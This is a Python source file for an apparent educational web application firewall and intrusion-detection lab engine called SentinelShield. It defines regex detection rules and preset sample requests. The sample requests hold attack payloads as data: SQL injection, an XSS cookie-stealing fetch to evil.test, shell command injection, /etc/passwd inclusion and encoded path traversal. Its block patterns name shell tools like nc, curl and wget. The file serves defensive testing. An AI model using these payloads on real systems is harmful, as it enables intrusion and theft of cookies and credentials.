"""
SentinelShield — Intrusion Detection & Web Application Firewall (WAF) Engine.

Pure Python standard-library implementation providing:
- Multi-pass URL decoding & HTTP request normalization (with pass tracking)
- 5-surface regex-based attack signature matching (Raw URL, Decoded URL, Headers, Raw Body, Decoded Body)
- Sliding-window per-IP rate limiting & brute-force detection
- Persistent JSONL security audit logging & CSV/JSON/Markdown export
- Ground-truth accuracy metrics tracking (TP, TN, FP, FN) for practical lab reporting
"""

from __future__ import annotations

import csv
import io
import json
import random
import re
import threading
import time
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import unquote_plus


SEVERITY_ORDER = {"Critical": 4, "High": 3, "Medium": 2, "Low": 1, "None": 0}


@dataclass
class Rule:
    id: str
    category: str
    severity: str
    action: str  # "BLOCK" or "FLAG"
    pattern: str
    description: str
    example: str
    flags: str = "i"
    active: bool = True
    hits: int = 0

    def compile(self) -> re.Pattern[str]:
        re_flags = 0
        flag_str = (self.flags or "i").lower()
        if "i" in flag_str:
            re_flags |= re.IGNORECASE
        if "m" in flag_str:
            re_flags |= re.MULTILINE
        if "s" in flag_str:
            re_flags |= re.DOTALL
        return re.compile(self.pattern, re_flags)


DEFAULT_RULES: List[Dict[str, Any]] = [
    {
        "id": "SQLI-001",
        "category": "SQL Injection",
        "severity": "Critical",
        "action": "BLOCK",
        "pattern": r"\b(union\s+(all\s+)?select|select\s+.+?\s+from)\b",
        "flags": "i",
        "description": "Detects UNION SELECT or SELECT...FROM SQL injection queries.",
        "example": "/api/users?id=1 UNION SELECT username, password FROM users--",
    },
    {
        "id": "SQLI-002",
        "category": "SQL Injection",
        "severity": "Critical",
        "action": "BLOCK",
        "pattern": r"('\s*(or|and)\s*\d+\s*=\s*\d+|\bor\s+true\b|--\s*$|;\s*drop\s+table\b)",
        "flags": "im",
        "description": "Detects boolean tautology bypasses (' OR 1=1) and destructive DROP TABLE payloads.",
        "example": "/login?user=admin' OR 1=1--",
    },
    {
        "id": "SQLI-003",
        "category": "SQL Injection",
        "severity": "High",
        "action": "BLOCK",
        "pattern": r"\b(sleep\s*\(\s*\d+\s*\)|benchmark\s*\(|waitfor\s+delay)\b",
        "flags": "i",
        "description": "Detects time-based blind SQL injection probes.",
        "example": "/api/item?id=5 AND SLEEP(5)",
    },
    {
        "id": "XSS-001",
        "category": "XSS",
        "severity": "High",
        "action": "BLOCK",
        "pattern": r"<\s*script\b[^>]*>([\s\S]*?<\/\s*script\s*>)?",
        "flags": "i",
        "description": "Detects inline or closing <script> HTML injection tags.",
        "example": "/search?q=<script>alert(document.cookie)</script>",
    },
    {
        "id": "XSS-002",
        "category": "XSS",
        "severity": "High",
        "action": "BLOCK",
        "pattern": r"(\bon(error|load|mouseover|focus|click|submit)\s*=|javascript\s*:)",
        "flags": "i",
        "description": "Detects DOM event handler attributes (onerror=, onload=) and javascript: URIs.",
        "example": "<img src=x onerror=alert(1)>",
    },
    {
        "id": "LFI-001",
        "category": "LFI",
        "severity": "Critical",
        "action": "BLOCK",
        "pattern": r"(/etc/passwd|/etc/shadow|/proc/self/environ|boot\.ini|win\.ini)",
        "flags": "i",
        "description": "Detects Local File Inclusion attempts targeting sensitive OS system files.",
        "example": "/download?file=../../../../etc/passwd",
    },
    {
        "id": "PATH-001",
        "category": "Path Traversal",
        "severity": "High",
        "action": "BLOCK",
        "pattern": r"(\.\./|\.\.\\|%2e%2e%2f|%252e%252e)",
        "flags": "i",
        "description": "Detects directory traversal sequences including URL-encoded variants.",
        "example": "/static?path=%252e%252e%252fconfig/secrets.yml",
    },
    {
        "id": "CMDI-001",
        "category": "Command Injection",
        "severity": "Critical",
        "action": "BLOCK",
        "pattern": r"([;|&`]\s*(ls|cat|whoami|id|uname|pwd|curl|wget|nc|bash|sh|ping)\b|\$\([^)]+\))",
        "flags": "i",
        "description": "Detects shell metacharacters chained with OS command execution.",
        "example": "/api/ping?host=8.8.8.8; whoami",
    },
    {
        "id": "SCAN-001",
        "category": "Scanner Detection",
        "severity": "Medium",
        "action": "FLAG",
        "pattern": r"\b(sqlmap|nikto|nmap|dirbuster|gobuster|wpscan|acunetix|masscan)\b",
        "flags": "i",
        "description": "Identifies automated vulnerability scanners via User-Agent or signatures.",
        "example": "User-Agent: sqlmap/1.7.2#stable",
    },
]


PRESETS: Dict[str, Dict[str, Any]] = {
    "normal": {
        "label": "Normal GET Request",
        "tag": "BENIGN",
        "subtitle": "Clean authenticated catalog search",
        "method": "GET",
        "ip": "192.168.1.45",
        "url": "/api/products?category=laptops&sort=price_asc",
        "headers": [
            ["Host", "shop.sentinel.local"],
            ["User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0"],
            ["Accept", "application/json"],
        ],
        "body": "",
        "truth": "benign",
    },
    "sqli": {
        "label": "SQL Injection (UNION)",
        "tag": "ATTACK",
        "subtitle": "UNION SELECT credential extraction",
        "method": "GET",
        "ip": "203.0.113.77",
        "url": "/api/users?id=1 UNION SELECT username, password FROM users--",
        "headers": [["Host", "shop.sentinel.local"], ["User-Agent", "Mozilla/5.0"]],
        "body": "",
        "truth": "malicious",
    },
    "xss": {
        "label": "XSS (<script>)",
        "tag": "ATTACK",
        "subtitle": "Reflected script tag injection",
        "method": "POST",
        "ip": "198.51.100.24",
        "url": "/api/comments",
        "headers": [
            ["Host", "shop.sentinel.local"],
            ["Content-Type", "application/json"],
            ["User-Agent", "Mozilla/5.0"],
        ],
        "body": '{"author":"guest","comment":"Nice post! <script>fetch(\'https://evil.test/steal?c=\'+document.cookie)</script>"}',
        "truth": "malicious",
    },
    "lfi": {
        "label": "LFI (/etc/passwd)",
        "tag": "ATTACK",
        "subtitle": "Local file inclusion attack",
        "method": "GET",
        "ip": "45.83.220.14",
        "url": "/preview?template=../../../../etc/passwd",
        "headers": [["Host", "shop.sentinel.local"], ["User-Agent", "curl/8.4.0"]],
        "body": "",
        "truth": "malicious",
    },
    "cmdi": {
        "label": "Command Injection",
        "tag": "ATTACK",
        "subtitle": "OS shell chaining in JSON body",
        "method": "POST",
        "ip": "185.220.101.9",
        "url": "/api/diagnostics/ping",
        "headers": [
            ["Host", "shop.sentinel.local"],
            ["Content-Type", "application/x-www-form-urlencoded"],
        ],
        "body": "target=127.0.0.1 && whoami && uname -a",
        "truth": "malicious",
    },
    "traversal": {
        "label": "Encoded Path Traversal",
        "tag": "ATTACK",
        "subtitle": "Double-URL-encoded %252e%252e bypass",
        "method": "GET",
        "ip": "91.199.212.52",
        "url": "/assets/download?file=%252e%252e%252f%252e%252e%252fapp%252f.env",
        "headers": [["Host", "shop.sentinel.local"], ["User-Agent", "python-requests/2.31.0"]],
        "body": "",
        "truth": "malicious",
    },
    "scanner": {
        "label": "Scanner User-Agent (sqlmap)",
        "tag": "ATTACK",
        "subtitle": "Automated recon signature in header",
        "method": "GET",
        "ip": "172.16.44.88",
        "url": "/admin/login.php?id=1",
        "headers": [
            ["Host", "shop.sentinel.local"],
            ["User-Agent", "sqlmap/1.7.8 (https://sqlmap.org)"],
        ],
        "body": "",
        "truth": "malicious",
    },
    "falsepositive": {
        "label": "False Positive Demo",
        "tag": "BENIGN",
        "subtitle": "Benign English prose with SQL keywords",
        "method": "POST",
        "ip": "192.168.1.92",
        "url": "/api/notes",
        "headers": [
            ["Host", "shop.sentinel.local"],
            ["Content-Type", "application/json"],
            ["User-Agent", "Mozilla/5.0"],
        ],
        "body": '{"title":"SQL Study Note","content":"Remember to select the best option from the dropdown menu."}',
        "truth": "benign",
    },
}


def safe_decode_with_passes(value: str) -> Tuple[str, int]:
    """Decode percent-encoded strings up to two passes to catch double encoding."""
    text = value or ""
    passes = 0
    for _ in range(2):
        decoded = unquote_plus(text)
        if decoded == text:
            break
        text = decoded
        passes += 1
    return text, passes


def format_iso(ts: float) -> str:
    return datetime.fromtimestamp(ts, tz=timezone.utc).isoformat()


@dataclass
class IPStats:
    ip: str
    total: int = 0
    blocked: int = 0
    flagged: int = 0
    timestamps: List[float] = field(default_factory=list)
    last_seen: float = 0.0
    manual_status: Optional[str] = None  # None or "BLOCKED"


class WAFEngine:
    """Thread-safe SentinelShield WAF detection, rate-limiting, and audit engine."""

    def __init__(self, log_file: Optional[Path] = None, seed: bool = True) -> None:
        self._lock = threading.RLock()
        self.log_file = Path(log_file) if log_file else None
        self.rules: List[Rule] = [Rule(**r) for r in DEFAULT_RULES]
        self.logs: List[Dict[str, Any]] = []
        self.ip_stats: Dict[str, IPStats] = {}
        self.rate_config: Dict[str, Any] = {
            "max_requests": 10,
            "window_seconds": 60,
            "auto_block": True,
        }
        self.accuracy: Dict[str, int] = {"tp": 0, "tn": 0, "fp": 0, "fn": 0}
        self._event_counter = 0

        if seed:
            self.seed_initial_telemetry()

    def seed_initial_telemetry(self) -> None:
        base_ts = time.time() - 45.0
        samples = [
            {**PRESETS["normal"], "ip": "192.168.1.45"},
            {**PRESETS["sqli"], "ip": "203.0.113.77"},
            {**PRESETS["normal"], "ip": "192.168.1.80", "url": "/dashboard/overview"},
            {**PRESETS["xss"], "ip": "198.51.100.24"},
            {**PRESETS["lfi"], "ip": "45.83.220.14"},
            {**PRESETS["scanner"], "ip": "172.16.44.88"},
            {**PRESETS["cmdi"], "ip": "185.220.101.9"},
            {**PRESETS["normal"], "ip": "192.168.1.45", "url": "/api/orders/history"},
        ]
        for idx, req in enumerate(samples):
            self.inspect_request(
                method=req["method"],
                url=req["url"],
                headers=req["headers"],
                body=req["body"],
                ip=req["ip"],
                truth=req["truth"],
                timestamp=base_ts + idx * 4.5,
            )

    def reset(self, reseed: bool = False) -> None:
        with self._lock:
            self.logs.clear()
            self.ip_stats.clear()
            self.accuracy = {"tp": 0, "tn": 0, "fp": 0, "fn": 0}
            self._event_counter = 0
            for rule in self.rules:
                rule.hits = 0
            if self.log_file and self.log_file.exists():
                self.log_file.write_text("", encoding="utf-8")
            if reseed:
                self.seed_initial_telemetry()

    def inspect_request(
        self,
        method: str = "GET",
        url: str = "/",
        headers: Optional[List[List[str]] | Dict[str, str]] = None,
        body: str = "",
        ip: str = "127.0.0.1",
        truth: str = "auto",
        timestamp: Optional[float] = None,
    ) -> Dict[str, Any]:
        with self._lock:
            now = timestamp if timestamp is not None else time.time()
            ip_clean = (ip or "0.0.0.0").strip()
            method_clean = (method or "GET").upper().strip()
            url_clean = url or "/"
            body_clean = body or ""

            if isinstance(headers, dict):
                header_pairs = [[str(k), str(v)] for k, v in headers.items()]
            elif isinstance(headers, list):
                header_pairs = [[str(pair[0]), str(pair[1])] for pair in headers if len(pair) >= 2]
            else:
                header_pairs = []

            headers_text = "\n".join(f"{k}: {v}" for k, v in header_pairs)
            decoded_url, url_decode_passes = safe_decode_with_passes(url_clean)
            decoded_body, body_decode_passes = safe_decode_with_passes(body_clean)

            surfaces: List[Tuple[str, str]] = [
                ("Raw URL", url_clean),
                ("Decoded URL", decoded_url),
                ("HTTP Headers", headers_text),
                ("Raw Body", body_clean),
                ("Decoded Body", decoded_body),
            ]

            matched_rules: List[Dict[str, Any]] = []
            matched_fragments: List[str] = []
            seen_fragments = set()

            for rule in self.rules:
                if not rule.active:
                    continue
                try:
                    compiled = rule.compile()
                except re.error:
                    continue

                hit_locations = []
                for loc_name, text in surfaces:
                    if not text:
                        continue
                    match = compiled.search(text)
                    if match and match.group(0):
                        frag = match.group(0)
                        hit_locations.append({"location": loc_name, "match": frag})
                        if frag not in seen_fragments:
                            seen_fragments.add(frag)
                            matched_fragments.append(frag)

                if hit_locations:
                    rule.hits += 1
                    matched_rules.append(
                        {
                            "id": rule.id,
                            "category": rule.category,
                            "severity": rule.severity,
                            "action": rule.action,
                            "pattern": f"/{rule.pattern}/{rule.flags}",
                            "description": rule.description,
                            "hits": hit_locations,
                        }
                    )

            # Sliding-window IP tracking
            ip_rec = self.ip_stats.get(ip_clean)
            if ip_rec is None:
                ip_rec = IPStats(ip=ip_clean)
                self.ip_stats[ip_clean] = ip_rec

            ip_rec.total += 1
            ip_rec.last_seen = now
            window_sec = float(self.rate_config["window_seconds"])
            ip_rec.timestamps.append(now)
            ip_rec.timestamps = [t for t in ip_rec.timestamps if (now - t) <= window_sec]

            window_count = len(ip_rec.timestamps)
            max_req = int(self.rate_config["max_requests"])
            rate_exceeded = window_count > max_req
            manually_blocked = ip_rec.manual_status == "BLOCKED"

            decision = "ALLOWED"
            primary_category = "Clean"
            max_severity = "None"
            confidence = 98
            reasons: List[str] = []

            if manually_blocked:
                decision = "BLOCKED"
                primary_category = "Rate Limit Abuse"
                max_severity = "High"
                confidence = 100
                reasons.append(f"Source IP {ip_clean} is manually blocked by administrator.")

            if matched_rules:
                matched_rules.sort(key=lambda r: SEVERITY_ORDER.get(r["severity"], 0), reverse=True)
                top = matched_rules[0]
                primary_category = top["category"]
                max_severity = top["severity"]
                if any(r["action"] == "BLOCK" for r in matched_rules):
                    decision = "BLOCKED"
                    confidence = min(99, 84 + len(matched_rules) * 6)
                elif decision != "BLOCKED":
                    decision = "SUSPICIOUS"
                    confidence = min(94, 72 + len(matched_rules) * 7)
                rule_ids = ", ".join(r["id"] for r in matched_rules)
                reasons.append(f"Matched {len(matched_rules)} WAF signature rule(s): {rule_ids}.")

            if rate_exceeded:
                if self.rate_config["auto_block"]:
                    decision = "BLOCKED"
                elif decision == "ALLOWED":
                    decision = "SUSPICIOUS"
                if primary_category == "Clean":
                    primary_category = "Rate Limit Abuse"
                if SEVERITY_ORDER.get(max_severity, 0) < SEVERITY_ORDER["High"]:
                    max_severity = "High"
                confidence = max(confidence, 95)
                reasons.append(
                    f"Rate limit threshold exceeded: {window_count}/{max_req} requests in {int(window_sec)}s."
                )

            if decision == "ALLOWED":
                reasons.append("No malicious signatures or rate-limit violations detected.")

            if decision == "BLOCKED":
                ip_rec.blocked += 1
            elif decision == "SUSPICIOUS":
                ip_rec.flagged += 1

            is_malicious_outcome = decision in ("BLOCKED", "SUSPICIOUS")
            if truth == "benign":
                if is_malicious_outcome:
                    self.accuracy["fp"] += 1
                    outcome = "FP"
                else:
                    self.accuracy["tn"] += 1
                    outcome = "TN"
            elif truth == "malicious":
                if is_malicious_outcome:
                    self.accuracy["tp"] += 1
                    outcome = "TP"
                else:
                    self.accuracy["fn"] += 1
                    outcome = "FN"
            else:
                if is_malicious_outcome:
                    self.accuracy["tp"] += 1
                    outcome = "TP"
                else:
                    self.accuracy["tn"] += 1
                    outcome = "TN"

            self._event_counter += 1
            entry: Dict[str, Any] = {
                "id": f"EVT-{self._event_counter:04d}",
                "timestamp": now,
                "iso_time": format_iso(now),
                "ip": ip_clean,
                "method": method_clean,
                "url": url_clean,
                "decoded_url": decoded_url,
                "url_decode_passes": url_decode_passes,
                "headers": header_pairs,
                "headers_text": headers_text,
                "body": body_clean,
                "decoded_body": decoded_body,
                "body_decode_passes": body_decode_passes,
                "decision": decision,
                "category": primary_category,
                "severity": max_severity,
                "confidence": confidence,
                "outcome": outcome,
                "reasons": reasons,
                "matched_rules": matched_rules,
                "matched_fragments": matched_fragments,
                "window_count": window_count,
                "window_max": max_req,
            }

            self.logs.insert(0, entry)
            if len(self.logs) > 500:
                self.logs.pop()

            if self.log_file:
                self.log_file.parent.mkdir(parents=True, exist_ok=True)
                with self.log_file.open("a", encoding="utf-8") as fh:
                    fh.write(json.dumps(entry) + "\n")

            return entry

    def toggle_rule(self, rule_id: str) -> Rule:
        with self._lock:
            for rule in self.rules:
                if rule.id == rule_id:
                    rule.active = not rule.active
                    return rule
            raise KeyError(f"Rule {rule_id} not found")

    def add_rule(
        self,
        rule_id: str,
        category: str,
        severity: str,
        action: str,
        pattern: str,
        description: str,
        example: str,
        flags: str = "i",
    ) -> Rule:
        with self._lock:
            clean_id = rule_id.strip().upper()
            if not clean_id:
                raise ValueError("Rule ID cannot be empty")
            if any(r.id == clean_id for r in self.rules):
                raise ValueError(f"Rule ID {clean_id} already exists")
            rule = Rule(
                id=clean_id,
                category=category,
                severity=severity,
                action=action,
                pattern=pattern,
                description=description,
                example=example,
                flags=flags or "i",
                active=True,
                hits=0,
            )
            try:
                rule.compile()
            except re.error as exc:
                raise ValueError(f"Invalid regex pattern: {exc}") from exc

            self.rules.insert(0, rule)
            return rule

    def set_rate_config(
        self,
        max_requests: Optional[int] = None,
        window_seconds: Optional[int] = None,
        auto_block: Optional[bool] = None,
    ) -> Dict[str, Any]:
        with self._lock:
            if max_requests is not None:
                self.rate_config["max_requests"] = max(1, int(max_requests))
            if window_seconds is not None:
                self.rate_config["window_seconds"] = max(5, int(window_seconds))
            if auto_block is not None:
                self.rate_config["auto_block"] = bool(auto_block)
            return dict(self.rate_config)

    def toggle_ip_block(self, ip: str) -> Dict[str, Any]:
        with self._lock:
            rec = self.ip_stats.get(ip)
            if rec is None:
                rec = IPStats(ip=ip, last_seen=time.time())
                self.ip_stats[ip] = rec
            rec.manual_status = None if rec.manual_status == "BLOCKED" else "BLOCKED"
            return self._serialize_ip_stats(rec)

    def simulate_mixed_traffic(self, count: int = 12) -> List[Dict[str, Any]]:
        ips = [
            "192.168.1.45",
            "192.168.1.72",
            "203.0.113.77",
            "198.51.100.24",
            "45.83.220.14",
            "91.199.212.52",
        ]
        normal_pool = [
            ("GET", "/api/products?page=1", ""),
            ("GET", "/about", ""),
            ("POST", "/api/cart", '{"itemId":42,"qty":1}'),
            ("GET", "/assets/logo.png", ""),
        ]
        attack_keys = ["sqli", "xss", "lfi", "cmdi", "traversal", "scanner"]
        results = []
        with self._lock:
            for _ in range(count):
                if random.random() < 0.55:
                    p = PRESETS[random.choice(attack_keys)]
                    results.append(
                        self.inspect_request(
                            method=p["method"],
                            url=p["url"],
                            headers=p["headers"],
                            body=p["body"],
                            ip=random.choice(ips),
                            truth="malicious",
                        )
                    )
                else:
                    method, url, body = random.choice(normal_pool)
                    results.append(
                        self.inspect_request(
                            method=method,
                            url=url,
                            headers=[["Host", "shop.sentinel.local"], ["User-Agent", "Mozilla/5.0"]],
                            body=body,
                            ip=random.choice(ips[:2]),
                            truth="benign",
                        )
                    )
        return results

    def simulate_brute_force(self, target_ip: str = "185.220.101.66") -> List[Dict[str, Any]]:
        results = []
        with self._lock:
            burst = int(self.rate_config["max_requests"]) + 4
            for i in range(burst):
                truth = "malicious" if i >= int(self.rate_config["max_requests"]) else "benign"
                results.append(
                    self.inspect_request(
                        method="POST",
                        url="/api/auth/login",
                        headers=[["Host", "shop.sentinel.local"], ["User-Agent", "Hydra/9.5"]],
                        body=f'{{"username":"admin","password":"attempt_{i + 1}"}}',
                        ip=target_ip,
                        truth=truth,
                    )
                )
        return results

    def _serialize_ip_stats(self, rec: IPStats) -> Dict[str, Any]:
        now = time.time()
        window_sec = float(self.rate_config["window_seconds"])
        rec.timestamps = [t for t in rec.timestamps if (now - t) <= window_sec]
        win_count = len(rec.timestamps)
        max_req = int(self.rate_config["max_requests"])
        pct = min(100, round((win_count / max_req) * 100)) if max_req else 0

        if rec.manual_status == "BLOCKED":
            status = "Manual Block"
        elif win_count > max_req and self.rate_config["auto_block"]:
            status = "Rate-Limited"
        elif rec.blocked > 0:
            status = "Flagged / Blocked"
        elif rec.flagged > 0 or pct >= 70:
            status = "Suspicious"
        else:
            status = "Clean"

        return {
            "ip": rec.ip,
            "total": rec.total,
            "blocked": rec.blocked,
            "flagged": rec.flagged,
            "window_count": win_count,
            "window_max": max_req,
            "usage_pct": pct,
            "last_seen": rec.last_seen,
            "iso_last_seen": format_iso(rec.last_seen) if rec.last_seen else None,
            "manual_status": rec.manual_status,
            "status": status,
        }

    def get_logs(
        self,
        search: str = "",
        decision: str = "ALL",
        category: str = "ALL",
        severity: str = "ALL",
    ) -> List[Dict[str, Any]]:
        with self._lock:
            q = search.strip().lower()
            out = []
            for log in self.logs:
                if decision != "ALL" and log["decision"] != decision:
                    continue
                if category != "ALL" and log["category"] != category:
                    continue
                if severity != "ALL" and log["severity"] != severity:
                    continue
                if q:
                    rule_ids = " ".join(r["id"] for r in log["matched_rules"])
                    hay = f"{log['id']} {log['ip']} {log['method']} {log['url']} {log['body']} {log['category']} {rule_ids}".lower()
                    if q not in hay:
                        continue
                out.append(log)
            return out

    def export_logs_csv(self, **filters: str) -> str:
        logs = self.get_logs(**filters)
        buf = io.StringIO()
        writer = csv.writer(buf)
        writer.writerow(["ID", "Timestamp", "IP", "Method", "URL", "Category", "Severity", "Decision", "Outcome", "MatchedRules"])
        for l in logs:
            writer.writerow(
                [
                    l["id"],
                    l["iso_time"],
                    l["ip"],
                    l["method"],
                    l["url"],
                    l["category"],
                    l["severity"],
                    l["decision"],
                    l["outcome"],
                    ";".join(r["id"] for r in l["matched_rules"]),
                ]
            )
        return buf.getvalue()

    def get_snapshot(self) -> Dict[str, Any]:
        with self._lock:
            total = len(self.logs)
            allowed = sum(1 for l in self.logs if l["decision"] == "ALLOWED")
            blocked = sum(1 for l in self.logs if l["decision"] == "BLOCKED")
            threats = total - allowed

            cat_counts: Dict[str, Dict[str, Any]] = {}
            for l in self.logs:
                if l["decision"] == "ALLOWED":
                    continue
                cat = l["category"]
                if cat not in cat_counts:
                    cat_counts[cat] = {"count": 0, "blocked": 0, "flagged": 0, "severity": l["severity"]}
                cat_counts[cat]["count"] += 1
                if l["decision"] == "BLOCKED":
                    cat_counts[cat]["blocked"] += 1
                else:
                    cat_counts[cat]["flagged"] += 1
                if SEVERITY_ORDER.get(l["severity"], 0) > SEVERITY_ORDER.get(cat_counts[cat]["severity"], 0):
                    cat_counts[cat]["severity"] = l["severity"]

            traffic = sorted(
                (self._serialize_ip_stats(rec) for rec in self.ip_stats.values()),
                key=lambda x: x["last_seen"],
                reverse=True,
            )

            fp = self.accuracy["fp"]
            fn = self.accuracy["fn"]
            denom = max(1, total)
            accuracy_pct = round(max(0.0, ((denom - fp - fn) / denom) * 100), 1) if total else 100.0

            return {
                "stats": {
                    "total": total,
                    "allowed": allowed,
                    "blocked": blocked,
                    "threats": threats,
                    "flagged_ips": sum(1 for t in traffic if t["status"] != "Clean"),
                    "unique_ips": len(traffic),
                    "accuracy_pct": accuracy_pct,
                    "accuracy": dict(self.accuracy),
                },
                "category_distribution": cat_counts,
                "rate_config": dict(self.rate_config),
                "rules": [asdict(r) for r in self.rules],
                "traffic": traffic,
                "logs": self.logs,
                "presets": PRESETS,
            }

    def generate_markdown_report(
        self,
        student_name: str = "Student",
        student_id: str = "CS-SEC-204",
        tools_used: str = "SentinelShield Python WAF, curl, Browser Inspector",
        purpose: str = "",
        notes: str = "",
        recommendations: str = "",
    ) -> str:
        snap = self.get_snapshot()
        st = snap["stats"]
        lines = [
            "# SentinelShield Practical Work Report",
            f"**Student:** {student_name} | **ID:** {student_id} | **Generated:** {format_iso(time.time())}",
            f"**Tools Used:** {tools_used}",
            "",
            "## 1. Purpose of the Experiment",
            purpose or "Analyze HTTP requests, evaluate WAF signature & rate-limiting detection, and interpret security logs.",
            "",
            "## 2. Executive Summary & Detection Accuracy",
            f"- Total Requests: {st['total']}",
            f"- Allowed Traffic: {st['allowed']}",
            f"- Blocked Attacks: {st['blocked']}",
            f"- Total Threats Detected: {st['threats']}",
            f"- Detection Accuracy: {st['accuracy_pct']}%",
            f"- False Positives (FP): {st['accuracy']['fp']}",
            f"- False Negatives (FN): {st['accuracy']['fn']}",
            "",
            "## 3. Distribution by Attack Category",
            "| Category | Total | Blocked | Flagged | Primary Severity |",
            "| --- | ---: | ---: | ---: | --- |",
        ]
        for cat, info in sorted(snap["category_distribution"].items(), key=lambda kv: kv[1]["count"], reverse=True):
            lines.append(f"| {cat} | {info['count']} | {info['blocked']} | {info['flagged']} | {info['severity']} |")
        if not snap["category_distribution"]:
            lines.append("| None | 0 | 0 | 0 | None |")

        lines.extend(
            [
                "",
                "## 4. Flagged IP Addresses",
                "| IP Address | Total Req | Blocked | Status |",
                "| --- | ---: | ---: | --- |",
            ]
        )
        flagged = [t for t in snap["traffic"] if t["status"] != "Clean"]
        for t in flagged:
            lines.append(f"| {t['ip']} | {t['total']} | {t['blocked']} | {t['status']} |")
        if not flagged:
            lines.append("| None | 0 | 0 | Clean |")

        if notes:
            lines.extend(["", "## 5. Interpretation Notes", notes])
        if recommendations:
            lines.extend(["", "## 6. Suggested Rule Improvements", recommendations])

        return "\n".join(lines)
